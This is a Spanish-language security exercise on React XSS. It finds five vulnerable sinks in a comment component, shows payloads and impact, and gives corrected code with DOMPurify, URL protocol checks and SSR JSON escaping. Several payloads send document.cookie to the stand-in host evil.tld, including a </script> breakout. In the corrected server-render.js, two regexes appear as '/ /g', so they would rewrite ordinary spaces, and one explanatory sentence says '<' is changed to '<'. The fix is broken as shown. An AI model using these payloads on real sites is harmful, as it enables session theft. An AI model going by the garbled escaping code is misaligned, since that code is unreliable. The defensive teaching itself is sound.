# Módulo 5 · Objetivo 7 — Ejercicio de Defensa React: `dangerouslySetInnerHTML` y URLs peligrosas

## Consigna
React escapa por defecto lo que se renderiza con llaves `{}`, pero ofrece "puertas traseras" que reintroducen XSS. Un componente de comentarios de una app React de Bitsion **las usa todas**. Identificar los puntos vulnerables (al menos **cinco**), dar payload e impacto, reescribir el componente corregido y responder las preguntas conceptuales.

---

## 1. Puntos vulnerables (clasificados)

| # | Código | Clasificación |
|---|---|---|
| **A** | `<div dangerouslySetInnerHTML={{ __html: comment.body }} />` | **HTML inyectado** |
| **B** | `<a href={comment.website}>` | **URL con esquema `javascript:`** |
| **C** | `bioRef.current.innerHTML = comment.authorBio` | **Acceso directo al DOM** |
| **D** | `comment.result = eval(comment.formula)` | **Evaluación de código** |
| **E** | `window.__INITIAL_STATE__ = ${JSON.stringify(initialState)}` | **Estado inicial incrustado en el HTML (SSR)** |

---

## 2. Payload, impacto y por qué React no lo bloquea

### A) `dangerouslySetInnerHTML` — HTML inyectado
**Payload (`comment.body`):**
```html
<img src=x onerror="fetch('https://evil.tld/?c='+document.cookie)">
```
**Por qué React no lo bloquea:** `dangerouslySetInnerHTML` es, por diseño, una **renuncia explícita** al escapado de React. Inserta el HTML **crudo** sin sanitizar (el nombre "dangerously" es la advertencia). **Impacto:** XSS almacenado que se ejecuta en el navegador de todo el que lea el comentario.

### B) `href={comment.website}` — URL `javascript:`
**Payload (`comment.website`):**
```
javascript:fetch('https://evil.tld/?c='+document.cookie)
```
**Por qué React no lo bloquea:** React **escapa el *valor*** del atributo (no podés romper las comillas), pero **no valida el *esquema*** de la URL. Un `href="javascript:..."` es sintácticamente válido, así que React lo renderiza y al **hacer clic** se ejecuta. Desde React 16.9 **emite una advertencia** en consola del tipo *"Warning: A future version of React will block javascript: URLs as a security precaution. Use event handlers instead if you can…"*, pero **no lo filtra todavía**. **Impacto:** XSS al interactuar con el link.

### C) `bioRef.current.innerHTML` — acceso directo al DOM
**Payload (`comment.authorBio`):**
```html
<img src=x onerror="alert(document.domain)">
```
**Por qué React no lo bloquea:** se escribe `.innerHTML` **directamente sobre un nodo del DOM** vía `ref`, **fuera del render de React**. React nunca ve ese contenido, así que no hay escapado ni sanitización. **Impacto:** DOM-XSS al montar el componente, sin interacción.

### D) `eval(comment.formula)` — evaluación de código
**Payload (`comment.formula`):**
```js
fetch('https://evil.tld/?c='+document.cookie)
```
**Por qué React no lo bloquea:** `eval` (y `new Function`) **ejecutan JavaScript arbitrario**; no tiene nada que ver con React ni con el escapado de la vista. Es un sink de ejecución directa. **Impacto:** ejecución de código arbitrario en el origen de la víctima (lo máximo).

### E) `JSON.stringify(initialState)` dentro de `<script>` — estado inicial (SSR)
**Payload (un campo de `initialState` controlado por el usuario, p. ej. el nombre o un comentario):**
```
</script><script>fetch('https://evil.tld/?c='+document.cookie)</script>
```
**Por qué React no lo bloquea:** `JSON.stringify` produce **JSON válido**, pero **no HTML-seguro**: no escapa `<`, así que la secuencia `</script>` dentro del string **cierra el `<script>`** y permite inyectar markup. El SSR lo incrusta tal cual. **Impacto:** XSS reflejado/almacenado desde el bootstrap de la página, antes de que React siquiera arranque.

---

## 3. Componente corregido

### `CommentCard.jsx`
```jsx
import DOMPurify from 'dompurify';

// Validación de URL: solo http/https (bloquea javascript:, data:, etc.)
function safeUrl(value) {
  try {
    const u = new URL(value);
    return ['http:', 'https:'].includes(u.protocol) ? u.href : '#';
  } catch {
    return '#';
  }
}

export default function CommentCard({ comment }) {
  // (A) Sanitizar AL RENDERIZAR, con configuración restrictiva (lista blanca)
  const cleanBody = DOMPurify.sanitize(comment.body ?? '', {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []
  });

  // (B) URL del autor validada
  const website = safeUrl(comment.website ?? '');

  return (
    <article>
      <h3>{comment.author}</h3>

      {/* (A) HTML enriquecido, pero sanitizado justo antes de insertarlo */}
      <div dangerouslySetInnerHTML={{ __html: cleanBody }} />

      {/* (B) Link solo si pasó la validación http/https */}
      {website !== '#' && (
        <a href={website} rel="nofollow noopener noreferrer">Sitio web del autor</a>
      )}

      {/* (C) Bio como TEXTO PLANO con llaves: React escapa. Sin ref ni innerHTML */}
      <div>{comment.authorBio}</div>

      {/* (D) eval/new Function eliminados por completo.
           Si de verdad hiciera falta calcular algo, se hace en el servidor
           o con un parser de expresiones seguro, nunca con eval. */}
    </article>
  );
}
```
> Se eliminaron `useEffect`, `useRef` y todo acceso directo al DOM. Si la **bio** necesitara HTML enriquecido, se sanitiza con DOMPurify igual que `body`, nunca con `innerHTML` sobre un ref.

### `server-render.js`
```js
export function renderPage(appHtml, initialState) {
  // (E) Escapar los caracteres que podrían cerrar el <script> o inyectar markup.
  // Lo mínimo (según la pista) es escapar '<'; sumamos > & y separadores de línea.
  const safeJson = JSON.stringify(initialState)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026')
    .replace(/ /g, '\\u2028')
    .replace(/ /g, '\\u2029');

  return `<!DOCTYPE html>
<html>
  <body>
    <div id="root">${appHtml}</div>
    <script>
      window.__INITIAL_STATE__ = ${safeJson};
    </script>
    <script src="/bundle.js"></script>
  </body>
</html>`;
}
```
> `appHtml` debe venir de `renderToString` de React (ya escapado). La inyección peligrosa era el `JSON.stringify` sin escapar: al cambiar `<` por `<`, el JSON sigue siendo válido pero **`</script>` deja de poder cerrar el bloque**.

**Resumen de las correcciones**
| Falla | Fix |
|---|---|
| A — `dangerouslySetInnerHTML` crudo | **DOMPurify** con `ALLOWED_TAGS`/`ALLOWED_ATTR` restrictivos, al renderizar. |
| B — `href` del usuario | **`new URL()`** + lista blanca de protocolos `http`/`https`. |
| C — `ref.innerHTML` | Render como **texto con `{}`**; sin `ref` ni acceso al DOM. |
| D — `eval(formula)` | **Eliminado**. (Cálculo en el servidor o parser seguro si se necesita.) |
| E — estado SSR | **`JSON.stringify(...).replace(/</g,'\\u003c')`** (+ `>`, `&`, separadores). |

---

## 4. Por qué no alcanza con sanitizar una sola vez al guardar

Conviene sanitizar **al renderizar** (en el sink, justo antes de insertar en el DOM), no solo al guardar, porque:

1. **La sanitización evoluciona.** El sanitizador (y el navegador) cambian; un payload que **evade** la versión de DOMPurify del momento se guardaría "limpio" y quedaría **persistido como confiable para siempre**. Sanitizar al render usa siempre la versión/contexto actuales.
2. **Mutation XSS (mXSS).** HTML "sanitizado" puede ser **re-parseado distinto** por el navegador al insertarlo. DOMPurify recomienda **sanitizar inmediatamente antes de la inserción** en el DOM, que es exactamente el contexto del render.
3. **El dato entra por muchas vías.** Importaciones, migraciones, otra API, herramientas de admin pueden escribir en la base **sin pasar** por el sanitizado de guardado. Sanitizar al leer/renderizar cubre **todas** las salidas.
4. **El contexto de salida varía.** El mismo dato puede ir a un comentario (HTML rico), a un `title` (texto plano), a un `href` (URL): cada sink necesita su propio tratamiento, decidido **en el render**.
5. **Es no destructivo.** Guardar el original permite re-sanitizar con reglas nuevas, editar, exportar sin pérdida.

> Lo ideal es **validar en la entrada** (lista blanca de formato) **y además sanitizar/codificar en la salida**. La barrera que efectivamente frena el XSS está en el render.

---

## 5. Bonus — JWT en `localStorage` vs. cookie `HttpOnly` (relación con Módulo III · Objetivo 1)

**Si el JWT está en `localStorage`:** es **accesible por cualquier JavaScript** del origen. Un XSS (como los A–E de este ejercicio) hace `localStorage.getItem('token')` y lo **exfiltra**. El atacante se lleva el token y lo usa **desde su propia máquina** hasta que expire → **toma de cuenta total**. `localStorage` **no tiene** equivalente a `HttpOnly`: siempre es legible por JS, así que el XSS = robo de token garantizado.

**Si el JWT está en una cookie `HttpOnly` (+ `Secure`, `SameSite`):** el JavaScript **no puede leerla** (`document.cookie` no la muestra), así que el XSS **no puede exfiltrar el token** para reusarlo offline/remoto. El XSS todavía puede **montar peticiones autenticadas** mientras la víctima está en la página (el navegador adjunta la cookie), pero **no se lleva la credencial**, lo que limita mucho el daño.

**Relación con Módulo III · Objetivo 1 (sesión en *ipj2*: JWT dentro de cookie `__Host-`, flags y claims):** ese laboratorio usaba justamente el **patrón seguro** — el JWT viajaba en una cookie con prefijo **`__Host-`**, que **obliga** a `Secure`, `Path=/` y sin `Domain`, atándola al host exacto, y marcada **`HttpOnly`**. Esa es precisamente la mitigación que a `localStorage` le falta: con `HttpOnly` el XSS no puede robar el token; con `localStorage` esa protección **es imposible**. Conclusión: **guardar el JWT en una cookie `HttpOnly`/`__Host-`** (como en ipj2) es más seguro frente a XSS que `localStorage`; aun así, lo primero sigue siendo **eliminar el XSS** (y sumar CSP).

---

## Referencias
- React — `dangerouslySetInnerHTML`: https://react.dev/reference/react-dom/components/common#dangerously-setting-the-inner-html
- DOMPurify (cure53): https://github.com/cure53/DOMPurify
